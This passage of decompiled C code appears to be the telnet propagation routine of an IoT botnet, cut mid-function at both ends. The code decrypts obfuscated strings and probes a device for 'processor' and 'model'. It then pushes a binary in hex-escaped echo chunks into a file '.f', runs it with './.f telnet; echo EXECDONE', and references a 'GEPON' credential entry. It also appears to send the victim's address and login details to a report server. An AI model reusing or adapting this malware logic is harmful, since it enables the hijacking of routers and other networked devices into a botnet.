                              *puVar64 = DAT_00086858;
                              piStack_197c = (int *)*puVar63;
                              local_1980[0] = '\x02';
                              local_1980[1] = '\0';
                              FUN_0005d0ec(uVar52,local_1980);
                            }
                          }
                          break;
                        case 9:
                          if (7 < uVar52) {
                            uVar76 = 0;
                            do {
                              iVar33 = iVar32 + uVar76;
                              if (*(char *)(iVar33 + 0x1c) == 'r') {
                                cVar70 = *(char *)(iVar33 + 0x1d);
                                bVar95 = cVar70 == 'o';
                                if (bVar95) {
                                  cVar70 = *(char *)(iVar33 + 0x1e);
                                }
                                if (bVar95 && cVar70 == 'c') {
                                  cVar70 = *(char *)(iVar33 + 0x1f);
                                  bVar95 = cVar70 == 'e';
                                  if (bVar95) {
                                    cVar70 = *(char *)(iVar33 + 0x20);
                                  }
                                  if (bVar95 && cVar70 == 's') {
                                    cVar70 = *(char *)(iVar33 + 0x21);
                                    bVar95 = cVar70 == 's';
                                    if (bVar95) {
                                      cVar70 = *(char *)(iVar33 + 0x22);
                                    }
                                    if ((bVar95 && cVar70 == 'o') &&
                                       (*(char *)(iVar33 + 0x23) == 'r')) {
                                      puVar48 = (uint *)(uVar76 + 8);
                                      if (uVar76 != 0xfffffff7) goto LAB_0004c610;
                                      break;
                                    }
                                  }
                                }
                              }
                              uVar76 = uVar76 + 1;
                            } while (uVar76 <= uVar52 - 8);
                          }
                          if (4 < uVar52) {
                            uVar76 = 0;
                            do {
                              iVar33 = iVar32 + uVar76;
                              cVar70 = *(char *)(iVar33 + 0x1c);
                              bVar95 = cVar70 == 'm';
                              if (bVar95) {
                                cVar70 = *(char *)(iVar33 + 0x1d);
                              }
                              if (bVar95 && cVar70 == 'o') {
                                cVar70 = *(char *)(iVar33 + 0x1e);
                                bVar95 = cVar70 == 'd';
                                if (bVar95) {
                                  cVar70 = *(char *)(iVar33 + 0x1f);
                                }
                                if ((bVar95 && cVar70 == 'e') && (*(char *)(iVar33 + 0x20) == 'l'))
                                goto code_r0x0004c604;
                              }
                              uVar76 = uVar76 + 1;
                              if (uVar52 - 5 < uVar76) break;
                            } while( true );
                          }
                          goto LAB_00051200;
                        case 10:
                          *piVar59 = 0;
                          puVar79 = DAT_000867ec;
                          *puVar57 = 0;
                          if (*(char *)((int)puVar79 + 0x186) != '\0') {
                            FUN_00039a00(pcVar67);
                            pbVar92 = (byte *)puVar79[0x60];
                            uVar76 = (uint)*(ushort *)(puVar79 + 0x61);
                            FUN_00036ed0(local_278,pcVar67,0x100);
                            if (uVar76 != 0) {
                              iVar33 = 0;
                              uVar85 = 0;
                              iVar34 = 0;
                              uVar52 = 1;
                              do {
                                uVar93 = (uVar52 >> 0x1f | uVar52 << 1) ^ 0xd800a4;
                                iVar33 = (iVar33 + 1) % 0x100;
                                bVar51 = *(byte *)((int)local_278 + iVar33);
                                uVar85 = bVar51 + uVar85;
                                sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
                                iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                bVar2 = *(byte *)((int)local_278 + iVar35);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uVar85 & 0xff));
                                iVar34 = (uint)bVar2 + iVar34;
                                *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
                                puVar82 = (uint *)(uint)*pbVar92;
                                if (-1 < (int)uVar52) {
                                  uVar93 = uVar52 >> 0x1f | uVar52 << 1;
                                }
                                uVar76 = uVar76 - 1;
                                uVar88 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (iVar34 + uVar85 & 0xff)) +
                                                   (uint)*(byte *)((int)local_278 + iVar35) & 0xff))
                                         ^ uVar93;
                                uVar52 = uVar88 & 0xff;
                                *pbVar92 = *pbVar92 ^ (byte)(uVar52 >> 4) ^
                                           ((byte)(uVar88 << 3) | (byte)(uVar52 >> 5));
                                pbVar92 = pbVar92 + 1;
                                uVar52 = uVar93;
                              } while (uVar76 != 0);
                              uVar52 = *puVar66;
                            }
                            *(undefined1 *)((int)puVar79 + 0x186) = 0;
                          }
                          pbVar92 = (byte *)puVar79[0x60];
                          uVar76 = FUN_000617fc(pbVar92);
                          if (uVar76 <= uVar52) {
                            uVar85 = 0;
                            iVar33 = iVar31;
                            do {
                              uVar93 = 0;
                              if (uVar76 != 0) {
                                while( true ) {
                                  puVar48 = (uint *)(uint)pbVar92[uVar93];
                                  if (puVar48 != (uint *)0x3f) {
                                    puVar82 = (uint *)(uint)*(byte *)(iVar33 + uVar93);
                                  }
                                  if (puVar48 != (uint *)0x3f && puVar82 != puVar48) break;
                                  uVar93 = uVar93 + 1;
                                  if (uVar76 == uVar93) goto LAB_0004f334;
                                }
                              }
                              if (uVar93 == uVar76) {
LAB_0004f334:
                                puVar82 = (uint *)(uVar85 + uVar76);
                                goto LAB_0004f338;
                              }
                              uVar85 = uVar85 + 1;
                              iVar33 = iVar33 + 1;
                            } while (uVar85 <= uVar52 - uVar76);
                          }
                          puVar82 = (uint *)0xffffffff;
LAB_0004f338:
                          FUN_00039a00(local_1980);
                          uVar52 = (uint)*(ushort *)(puVar79 + 0x61);
                          FUN_00036ed0(local_278,local_1980,0x100);
                          if (uVar52 != 0) {
                            iVar33 = 0;
                            bVar51 = 0;
                            cVar70 = '\0';
                            uVar76 = 1;
                            do {
                              iVar33 = (iVar33 + 1) % 0x100;
                              cVar3 = *(char *)((int)local_278 + iVar33);
                              bVar51 = cVar3 + bVar51;
                              sVar1 = (short)iVar33 + (ushort)bVar51;
                              iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              cVar4 = *(char *)((int)local_278 + iVar34);
                              *(undefined1 *)((int)local_278 + iVar33) =
                                   *(undefined1 *)((int)local_278 + (uint)bVar51);
                              cVar70 = cVar4 + cVar70;
                              *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                              uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar76) {
                                uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                              }
                              uVar52 = uVar52 - 1;
                              uVar93 = *(byte *)((int)local_278 +
                                                ((uint)*(byte *)((int)local_278 +
                                                                (uint)(byte)(cVar70 + bVar51)) +
                                                 (uint)*(byte *)((int)local_278 + iVar34) & 0xff)) ^
                                       uVar85;
                              uVar76 = uVar93 & 0xff;
                              *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                         ((byte)(uVar93 << 3) | (byte)(uVar76 >> 5));
                              pbVar92 = pbVar92 + 1;
                              uVar76 = uVar85;
                            } while (uVar52 != 0);
                          }
                          *(undefined1 *)((int)puVar79 + 0x186) = 1;
                          puVar48 = (uint *)((int)puVar82 + 1);
                          if ((uint *)((int)puVar82 + 1) != (uint *)0x0) {
                            puVar48 = puVar82;
                          }
                          if (0 < (int)puVar48) {
                            if ((DAT_0008680c != 0) && (0 < (int)DAT_00086810)) {
                              iVar33 = *piVar58;
                              if (iVar33 < (int)(DAT_00086810 + 0x1ff >> 9)) {
                                uVar52 = DAT_00086810 + 0x1ff >> 9;
                                iVar34 = 0;
                                do {
                                  if ((int)uVar52 <= iVar33) break;
                                  iVar36 = DAT_00086810 + iVar33 * -0x200;
                                  iVar35 = iVar36;
                                  if (0x1ff < iVar36) {
                                    iVar35 = 0x200;
                                  }
                                  if (iVar33 == 0) {
                                    iVar37 = 0x27;
                                    local_1980[0] = (char)uVar7;
                                    local_1980[1] = SUB41(uVar7,1);
                                    auStack_197e = SUB42(uVar7,2);
                                    cStack_1978 = (char)uStack_1a30;
                                    uStack_1977 = (undefined2)((ulonglong)uStack_1a30 >> 8);
                                    uStack_1975 = (undefined5)((ulonglong)uStack_1a30 >> 0x18);
                                    local_1970 = (char  [8])uVar9;
                                    acStack_1968 = (char  [8])uVar10;
                                    local_1960._0_8_ = uVar11;
                                    piStack_197c = (int *)uVar8;
                                  }
                                  else {
                                    iVar37 = 10;
                                    cStack_1978 = ' ';
                                    uStack_1977 = 0x27;
                                    local_1980[0] = (char)uVar12;
                                    local_1980[1] = SUB81(uVar12,1);
                                    auStack_197e = SUB82(uVar12,2);
                                    piStack_197c = SUB84(uVar12,4);
                                  }
                                  if (0 < iVar36) {
                                    if (iVar35 < 2) {
                                      iVar35 = 1;
                                    }
                                    iVar36 = 0;
                                    pbVar92 = (byte *)(DAT_0008680c + iVar33 * 0x200);
                                    do {
                                      cVar70 = "0123456789abcdef"[*pbVar92 >> 4];
                                      cVar3 = "0123456789abcdef"[*pbVar92 & 0xf];
                                      pcVar67 = local_1980 + iVar36 + iVar37;
                                      pcVar67[0] = '\\';
                                      pcVar67[1] = 'x';
                                      iVar36 = iVar36 + 4;
                                      pcVar67[3] = cVar3;
                                      pcVar67[2] = cVar70;
                                      pbVar92 = pbVar92 + 1;
                                    } while (iVar35 * 4 != iVar36);
                                    iVar37 = iVar37 + iVar36;
                                  }
                                  pcVar67 = local_1980 + iVar37;
                                  pcVar67[0] = '\'';
                                  pcVar67[1] = ' ';
                                  auStack_197e[iVar37] = 0x3e;
                                  iVar35 = iVar37 + 3;
                                  if (iVar33 != 0) {
                                    local_1980[iVar35] = '>';
                                    iVar35 = iVar37 + 4;
                                  }
                                  builtin_strncpy(local_1980 + iVar35," .f\r",4);
                                  *(undefined1 *)((int)&piStack_197c + iVar35) = 10;
                                  FUN_0005d2e8(*puVar74,local_1980,iVar35 + 5);
                                  *piVar58 = *piVar58 + 1;
                                  FUN_000630b0(3000);
                                  iVar33 = *piVar58;
                                  iVar34 = iVar34 + 1;
                                } while (iVar34 != 0xc);
                                if (iVar33 < (int)uVar52) goto LAB_0004bd4c;
                              }
                            }
                            FUN_0005d2e8(*puVar74,"./.f telnet; echo EXECDONE\r\n",0x1c);
                            *piVar77 = 0xb;
                            *(int *)(iVar25 + 8) = *(int *)(iVar25 + 8) + 5;
                          }
                          goto LAB_0004bd4c;
                        case 0xb:
                          if (*(char *)((int)DAT_000867ec + 6) != '\0') {
                            FUN_00039a00(pcVar67);
                            uVar76 = (uint)*(ushort *)(puVar79 + 1);
                            pbVar92 = (byte *)*puVar79;
                            FUN_00036ed0(local_278,pcVar67,0x100);
                            if (uVar76 != 0) {
                              iVar33 = 0;
                              uVar85 = 0;
                              iVar34 = 0;
                              uVar52 = 1;
                              do {
                                uVar93 = (uVar52 >> 0x1f | uVar52 << 1) ^ 0xd800a4;
                                iVar33 = (iVar33 + 1) % 0x100;
                                bVar51 = *(byte *)((int)local_278 + iVar33);
                                uVar85 = bVar51 + uVar85;
                                sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
                                iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                bVar2 = *(byte *)((int)local_278 + iVar35);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uVar85 & 0xff));
                                iVar34 = (uint)bVar2 + iVar34;
                                *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
                                puVar82 = (uint *)(uint)*pbVar92;
                                if (-1 < (int)uVar52) {
                                  uVar93 = uVar52 >> 0x1f | uVar52 << 1;
                                }
                                uVar76 = uVar76 - 1;
                                uVar88 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (iVar34 + uVar85 & 0xff)) +
                                                   (uint)*(byte *)((int)local_278 + iVar35) & 0xff))
                                         ^ uVar93;
                                uVar52 = uVar88 & 0xff;
                                *pbVar92 = *pbVar92 ^ (byte)(uVar52 >> 4) ^
                                           ((byte)(uVar88 << 3) | (byte)(uVar52 >> 5));
                                pbVar92 = pbVar92 + 1;
                                uVar52 = uVar93;
                              } while (uVar76 != 0);
                              uVar52 = *puVar66;
                            }
                            *(undefined1 *)((int)puVar79 + 6) = 0;
                          }
                          uVar76 = (uint)*(ushort *)(puVar79 + 1);
                          pbVar92 = (byte *)*puVar79;
                          local_198c = (uint *)0xffffffff;
                          if (uVar76 <= uVar52) {
                            uVar85 = 0;
                            iVar33 = iVar31;
                            do {
                              uVar93 = 0;
                              if (uVar76 != 0) {
                                while( true ) {
                                  puVar48 = (uint *)(uint)pbVar92[uVar93];
                                  if (puVar48 != (uint *)0x3f) {
                                    puVar82 = (uint *)(uint)*(byte *)(iVar33 + uVar93);
                                  }
                                  if (puVar48 != (uint *)0x3f && puVar82 != puVar48) break;
                                  uVar93 = uVar93 + 1;
                                  if (uVar76 == uVar93) goto LAB_0004e2f4;
                                }
                              }
                              if (uVar93 == uVar76) {
LAB_0004e2f4:
                                local_198c = (uint *)(uVar85 + uVar76);
                                break;
                              }
                              uVar85 = uVar85 + 1;
                              iVar33 = iVar33 + 1;
                            } while (uVar85 <= uVar52 - uVar76);
                          }
                          FUN_00039a00(local_1980);
                          FUN_00036ed0(local_278,local_1980,0x100);
                          if (uVar76 != 0) {
                            iVar33 = 0;
                            bVar51 = 0;
                            cVar70 = '\0';
                            uVar52 = 1;
                            do {
                              uVar85 = (uVar52 >> 0x1f | uVar52 << 1) ^ 0xd800a4;
                              iVar33 = (iVar33 + 1) % 0x100;
                              cVar3 = *(char *)((int)local_278 + iVar33);
                              bVar51 = cVar3 + bVar51;
                              sVar1 = (short)iVar33 + (ushort)bVar51;
                              iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              cVar4 = *(char *)((int)local_278 + iVar34);
                              *(undefined1 *)((int)local_278 + iVar33) =
                                   *(undefined1 *)((int)local_278 + (uint)bVar51);
                              cVar70 = cVar4 + cVar70;
                              *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                              if (-1 < (int)uVar52) {
                                uVar85 = uVar52 >> 0x1f | uVar52 << 1;
                              }
                              uVar76 = uVar76 - 1;
                              uVar93 = *(byte *)((int)local_278 +
                                                ((uint)*(byte *)((int)local_278 +
                                                                (uint)(byte)(cVar70 + bVar51)) +
                                                 (uint)*(byte *)((int)local_278 + iVar34) & 0xff)) ^
                                       uVar85;
                              uVar52 = uVar93 & 0xff;
                              *pbVar92 = *pbVar92 ^ (byte)(uVar52 >> 4) ^
                                         ((byte)(uVar93 << 3) | (byte)(uVar52 >> 5));
                              pbVar92 = pbVar92 + 1;
                              uVar52 = uVar85;
                            } while (uVar76 != 0);
                          }
                          *(undefined1 *)((int)puVar79 + 6) = 1;
                          puVar48 = (uint *)((int)local_198c + 1);
                          if ((uint *)((int)local_198c + 1) != (uint *)0x0) {
                            puVar48 = local_198c;
                          }
                          if ((int)puVar48 < 1) goto LAB_0004bd4c;
                          piVar45 = (int *)thunk_FUN_0005b8cc(0xc);
                          if (piVar45 != (int *)0x0) {
                            uVar52 = *puVar63;
                            *piVar45 = 0;
                            piVar45[1] = 0;
                            piVar45[2] = 0;
                            puVar46 = (undefined1 *)thunk_FUN_0005b8cc(4);
                            if (puVar46 == (undefined1 *)0x0) {
                              iVar33 = 0;
                              iVar34 = 2;
                              uVar24 = *puVar28;
                              puVar47 = (undefined1 *)FUN_0005c750(0,2);
                            }
                            else {
                              *piVar45 = (int)puVar46;
                              puVar46[2] = (char)(uVar52 >> 8);
                              puVar46[1] = (char)(uVar52 >> 0x10);
                              *puVar46 = (char)(uVar52 >> 0x18);
                              iVar34 = 6;
                              puVar46[3] = (char)uVar52;
                              iVar33 = 4;
                              uVar24 = *puVar28;
                              piVar45[2] = 4;
                              puVar47 = (undefined1 *)FUN_0005c750(puVar46,6);
                            }
                            if (puVar47 != (undefined1 *)0x0) {
                              *piVar45 = (int)puVar47;
                              puVar47[iVar33] = (char)((ushort)uVar24 >> 8);
                              (puVar47 + iVar33)[1] = (char)uVar24;
                              piVar45[2] = iVar34;
                              puVar46 = puVar47;
                              iVar33 = iVar34;
                            }
                            uVar69 = *(undefined4 *)*piVar56;
                            iVar36 = FUN_000617fc(uVar69);
                            iVar35 = iVar33 + 4;
                            iVar34 = FUN_0005c750(puVar46,iVar35);
                            if (iVar34 == 0) {
                              iVar34 = *piVar45;
                              iVar35 = piVar45[2];
                            }
                            else {
                              *piVar45 = iVar34;
                              puVar46 = (undefined1 *)(iVar34 + iVar33);
                              *puVar46 = (char)((uint)iVar36 >> 0x18);
                              puVar46[2] = (char)((uint)iVar36 >> 8);
                              puVar46[3] = (char)iVar36;
                              puVar46[1] = (char)((uint)iVar36 >> 0x10);
                              piVar45[2] = iVar35;
                            }
                            if (iVar36 != 0) {
                              iVar33 = FUN_0005c750(iVar34);
                              if (iVar33 != 0) {
                                *piVar45 = iVar33;
                                FUN_00036ed0(iVar33 + iVar35,uVar69,iVar36);
                                piVar45[2] = iVar35 + iVar36;
                                iVar35 = iVar35 + iVar36;
                                iVar34 = iVar33;
                              }
                            }
                            uVar69 = *(undefined4 *)(*piVar56 + 4);
                            iVar33 = FUN_000617fc(uVar69);
                            iVar37 = iVar35 + 4;
                            iVar36 = FUN_0005c750(iVar34,iVar37);
                            if (iVar36 != 0) {
                              *piVar45 = iVar36;
                              puVar46 = (undefined1 *)(iVar36 + iVar35);
                              *puVar46 = (char)((uint)iVar33 >> 0x18);
                              puVar46[2] = (char)((uint)iVar33 >> 8);
                              puVar46[3] = (char)iVar33;
                              puVar46[1] = (char)((uint)iVar33 >> 0x10);
                              piVar45[2] = iVar37;
                              iVar35 = iVar37;
                              iVar34 = iVar36;
                            }
                            if (iVar33 != 0) {
                              iVar36 = iVar35 + iVar33;
                              iVar34 = FUN_0005c750(iVar34,iVar36);
                              if (iVar34 == 0) {
                                iVar34 = *piVar45;
                                iVar35 = piVar45[2];
                              }
                              else {
                                *piVar45 = iVar34;
                                FUN_00036ed0(iVar34 + iVar35,uVar69,iVar33);
                                piVar45[2] = iVar36;
                                iVar35 = iVar36;
                              }
                            }
                            puVar48 = (uint *)(iVar35 + 1);
                            iVar33 = FUN_0005c750(iVar34,puVar48);
                            if (iVar33 == 0) {
                              puVar48 = (uint *)piVar45[2];
                            }
                            else {
                              *piVar45 = iVar33;
                              *(undefined1 *)(iVar33 + iVar35) = 1;
                              piVar45[2] = (int)puVar48;
                            }
                          }
                          local_1980[0] = 'e';
                          auStack_197e = SUB42(puVar48,0);
                          FUN_00063100(DAT_0008688c,local_1980,4);
                          FUN_00063100(DAT_0008688c,*piVar45,puVar48);
                          thunk_FUN_0005ae1c(piVar45[1]);
                          thunk_FUN_0005ae1c(piVar45);
                          if (-1 < (int)*puVar74) {
                            FUN_00062d9c();
                          }
                          if (*piVar59 != 0) {
                            thunk_FUN_0005ae1c();
                            *piVar59 = 0;
                            *piVar58 = 0;
                            *puVar57 = 0;
                          }
                          if (*piVar60 != 0) {
                            thunk_FUN_0005ae1c();
                            *piVar60 = 0;
                            *pbVar62 = 0;
                          }
                          *piVar77 = 0;
                          *puVar74 = 0xffffffff;
                          puVar82 = local_198c;
                          break;
                        case 0xc:
                          if (*(char *)((int)DAT_000867ec + 0x196) == '\0') {
                            pbVar92 = (byte *)DAT_000867ec[100];
                          }
                          else {
                            FUN_00039a00(pcVar67);
                            pbVar92 = (byte *)puVar79[100];
                            uVar76 = (uint)*(ushort *)(puVar79 + 0x65);
                            FUN_00036ed0(local_278,pcVar67,0x100);
                            if (uVar76 != 0) {
                              iVar33 = 0;
                              uVar85 = 0;
                              iVar34 = 0;
                              uVar52 = 1;
                              do {
                                uVar93 = (uVar52 >> 0x1f | uVar52 << 1) ^ 0xd800a4;
                                iVar33 = (iVar33 + 1) % 0x100;
                                bVar51 = *(byte *)((int)local_278 + iVar33);
                                uVar85 = bVar51 + uVar85;
                                sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
                                iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                bVar2 = *(byte *)((int)local_278 + iVar35);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uVar85 & 0xff));
                                iVar34 = (uint)bVar2 + iVar34;
                                *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
                                puVar82 = (uint *)(uint)*pbVar92;
                                if (-1 < (int)uVar52) {
                                  uVar93 = uVar52 >> 0x1f | uVar52 << 1;
                                }
                                uVar76 = uVar76 - 1;
                                uVar88 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (iVar34 + uVar85 & 0xff)) +
                                                   (uint)*(byte *)((int)local_278 + iVar35) & 0xff))
                                         ^ uVar93;
                                uVar52 = uVar88 & 0xff;
                                *pbVar92 = *pbVar92 ^ (byte)(uVar52 >> 4) ^
                                           ((byte)(uVar88 << 3) | (byte)(uVar52 >> 5));
                                pbVar92 = pbVar92 + 1;
                                uVar52 = uVar93;
                              } while (uVar76 != 0);
                              uVar52 = *puVar66;
                            }
                            *(undefined1 *)((int)puVar79 + 0x196) = 0;
                            pbVar92 = (byte *)puVar79[100];
                          }
                          if (8 < uVar52) {
                            puVar48 = (uint *)(uint)*pbVar92;
                            uVar76 = 0;
                            do {
                              uVar85 = iVar32 + uVar76;
                              if (puVar48 != (uint *)0x3f) {
                                puVar82 = (uint *)(uint)*(byte *)(uVar85 + 0x1c);
                              }
                              if (puVar48 == (uint *)0x3f || puVar82 == puVar48) {
                                puVar78 = (uint *)(uint)pbVar92[1];
                                if (puVar78 != (uint *)0x3f) {
                                  puVar82 = (uint *)(uint)*(byte *)(uVar85 + 0x1d);
                                }
                                if (puVar78 == (uint *)0x3f || puVar82 == puVar78) {
                                  puVar78 = (uint *)(uint)pbVar92[2];
                                  if (puVar78 != (uint *)0x3f) {
                                    puVar82 = (uint *)(uint)*(byte *)(uVar85 + 0x1e);
                                  }
                                  if (puVar78 == (uint *)0x3f || puVar82 == puVar78) {
                                    puVar78 = (uint *)(uint)pbVar92[3];
                                    if (puVar78 != (uint *)0x3f) {
                                      puVar82 = (uint *)(uint)*(byte *)(uVar85 + 0x1f);
                                    }
                                    if (puVar78 == (uint *)0x3f || puVar82 == puVar78) {
                                      puVar78 = (uint *)(uint)pbVar92[4];
                                      if (puVar78 != (uint *)0x3f) {
                                        puVar82 = (uint *)(uint)*(byte *)(uVar85 + 0x20);
                                      }
                                      if (puVar78 == (uint *)0x3f || puVar82 == puVar78) {
                                        puVar78 = (uint *)(uint)pbVar92[5];
                                        if (puVar78 != (uint *)0x3f) {
                                          puVar82 = (uint *)(uint)*(byte *)(uVar85 + 0x21);
                                        }
                                        if (puVar78 == (uint *)0x3f || puVar82 == puVar78) {
                                          puVar78 = (uint *)(uint)pbVar92[6];
                                          if (puVar78 != (uint *)0x3f) {
                                            puVar82 = (uint *)(uint)*(byte *)(uVar85 + 0x22);
                                          }
                                          if (puVar78 == (uint *)0x3f || puVar82 == puVar78) {
                                            puVar78 = (uint *)(uint)pbVar92[7];
                                            if (puVar78 != (uint *)0x3f) {
                                              puVar82 = (uint *)(uint)*(byte *)(uVar85 + 0x23);
                                            }
                                            if (puVar78 == (uint *)0x3f || puVar82 == puVar78) {
                                              uVar93 = (uint)pbVar92[8];
                                              if (uVar93 != 0x3f) {
                                                uVar85 = (uint)*(byte *)(uVar85 + 0x24);
                                              }
                                              if (uVar93 == 0x3f || uVar85 == uVar93) {
                                                puVar82 = (uint *)(uVar76 + 9);
                                                goto LAB_0004efec;
                                              }
                                            }
                                          }
                                        }
                                      }
                                    }
                                  }
                                }
                              }
                              uVar76 = uVar76 + 1;
                            } while (uVar76 <= uVar52 - 9);
                          }
                          puVar82 = (uint *)0xffffffff;
LAB_0004efec:
                          FUN_00039a00(local_1980);
                          uVar52 = (uint)*(ushort *)(puVar79 + 0x65);
                          FUN_00036ed0(local_278,local_1980,0x100);
                          if (uVar52 != 0) {
                            iVar33 = 0;
                            bVar51 = 0;
                            cVar70 = '\0';
                            uVar76 = 1;
                            do {
                              iVar33 = (iVar33 + 1) % 0x100;
                              cVar3 = *(char *)((int)local_278 + iVar33);
                              bVar51 = cVar3 + bVar51;
                              sVar1 = (short)iVar33 + (ushort)bVar51;
                              iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              cVar4 = *(char *)((int)local_278 + iVar34);
                              *(undefined1 *)((int)local_278 + iVar33) =
                                   *(undefined1 *)((int)local_278 + (uint)bVar51);
                              cVar70 = cVar4 + cVar70;
                              *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                              uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar76) {
                                uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                              }
                              uVar52 = uVar52 - 1;
                              uVar93 = *(byte *)((int)local_278 +
                                                ((uint)*(byte *)((int)local_278 +
                                                                (uint)(byte)(cVar70 + bVar51)) +
                                                 (uint)*(byte *)((int)local_278 + iVar34) & 0xff)) ^
                                       uVar85;
                              uVar76 = uVar93 & 0xff;
                              *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                         ((byte)(uVar93 << 3) | (byte)(uVar76 >> 5));
                              pbVar92 = pbVar92 + 1;
                              uVar76 = uVar85;
                            } while (uVar52 != 0);
                          }
                          *(undefined1 *)((int)puVar79 + 0x196) = 1;
                          puVar48 = (uint *)((int)puVar82 + 1);
                          if ((uint *)((int)puVar82 + 1) != (uint *)0x0) {
                            puVar48 = puVar82;
                          }
                          if (0 < (int)puVar48) {
                            uVar24 = FUN_0005d1a8(0x1a);
                            *puVar28 = uVar24;
                            if (*piVar60 == 0) {
                              iVar33 = thunk_FUN_0005b8cc(0x19c);
                              puVar79 = &DAT_00015f08;
                              *piVar60 = iVar33;
                              while ((iVar34 = FUN_000615bc(*puVar79,&DAT_0001261f), iVar34 != 0 ||
                                     (iVar34 = FUN_000615bc(puVar79[1],"GEPON"), iVar34 != 0))) {
                                puVar79 = puVar79 + 2;
                              }
                              uVar69 = puVar79[1];
                              *(undefined4 *)(iVar33 + 8) = *puVar79;
                              *(undefined4 *)(iVar33 + 0xc) = uVar69;
                              *(undefined1 *)(*piVar60 + 0x198) = 1;
                            }
                            uVar52 = *puVar74;
                            *(undefined1 *)(iVar25 + 0x431) = 0;
                            if (-1 < (int)uVar52) {
                              FUN_00062d9c();
                            }
                            if (*piVar59 != 0) {
                              thunk_FUN_0005ae1c();
                              *piVar59 = 0;
                              *piVar58 = 0;
                              *puVar57 = 0;
                            }
                            *piVar77 = 0;
                            *puVar74 = 0xffffffff;
                            if (*puVar74 != 0xffffffff) {
                              FUN_00062d9c();
                            }
                            uVar52 = FUN_0005d44c(2,1,0);
                            *puVar74 = uVar52;
                            if (uVar52 != 0xffffffff) {
                              *piVar59 = 0;
                              *piVar58 = 0;
                              *puVar57 = 0;
                              FUN_00061140(puVar66,0,0x404);
                              uVar76 = FUN_0005a8bc(uVar52,3,0);
                              FUN_0005a8bc(uVar52,4,uVar76 | 0x800);
                              *piVar77 = 1;
                              uVar52 = *puVar74;
                              auStack_197e = (undefined1  [2])*puVar28;
                              *puVar64 = DAT_00086858;
                              piStack_197c = (int *)*puVar63;
                              local_1980[0] = '\x02';
                              local_1980[1] = '\0';
                              FUN_0005d0ec(uVar52,local_1980);
                            }
                          }
                          goto LAB_0004bd4c;
                        }
                        goto LAB_0004bd5c;
                      }
                      if (*piVar41 == 0xb) goto LAB_0004b908;
                    }
                    if (-1 < (int)*puVar74) {
                      FUN_00062d9c();
                    }
                    if (*piVar59 != 0) {
                      thunk_FUN_0005ae1c();
                      *piVar59 = 0;
                      *piVar58 = 0;
                      *puVar57 = 0;
                    }
                    if (*piVar60 != 0) {
                      thunk_FUN_0005ae1c();
                      *piVar60 = 0;
                      *pbVar62 = 0;
                    }
                    *piVar77 = 0;
                    *puVar74 = 0xffffffff;
                  }
                }
                else {
                  local_1980[0] = '\0';
                  local_1980[1] = '\0';
                  auStack_197e = (undefined1  [2])0x0;
                  local_278[0] = CONCAT44(local_278[0]._4_4_,4);
                  iVar27 = FUN_0005d154(*puVar74,local_1980,local_278);
                  if (CONCAT22(auStack_197e,CONCAT11(local_1980[1],local_1980[0])) == 0 &&
                      iVar27 == 0) {
                    *piVar77 = 2;
                    *(undefined4 *)(iVar25 + 0x18) = 0;
                  }
                  else {
                    if (-1 < (int)*puVar74) {
                      FUN_00062d9c();
                    }
                    if (*(int *)(iVar25 + 0x424) != 0) {
                      thunk_FUN_0005ae1c();
                      *(int *)(iVar25 + 0x424) = 0;
                      *(undefined4 *)(iVar25 + 0x428) = 0;
                      *(undefined4 *)(iVar25 + 0x42c) = 0;
                    }
                    if (*(int *)(iVar25 + 0x434) != 0) {
                      thunk_FUN_0005ae1c();
                      *(int *)(iVar25 + 0x434) = 0;
                      *(undefined1 *)(iVar25 + 0x430) = 0;
                    }
                    *piVar77 = 0;
                    *puVar74 = 0xffffffff;
                  }
                }
              }
            }
LAB_0004b908:
            uVar97 = CONCAT44(DAT_0008685c,DAT_00086858);
            piVar86 = (int *)((int)piVar86 + 1);
            local_19cc = local_19cc + 0x43c;
            local_19c8 = local_19c8 + 0x43c;
            local_19c4 = local_19c4 + 0x43c;
          } while (piVar86 != (int *)0x200);
        }
      } while( true );
    }
    FUN_00062d9c(DAT_0008321c);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
code_r0x0004c604:
  puVar48 = (uint *)(uVar76 + 5);
  if (uVar76 == 0xfffffffa) goto LAB_00051200;
LAB_0004c610:
  if (2 < uVar52) {
    uVar52 = uVar52 - 3;
    uVar76 = 0;
    do {
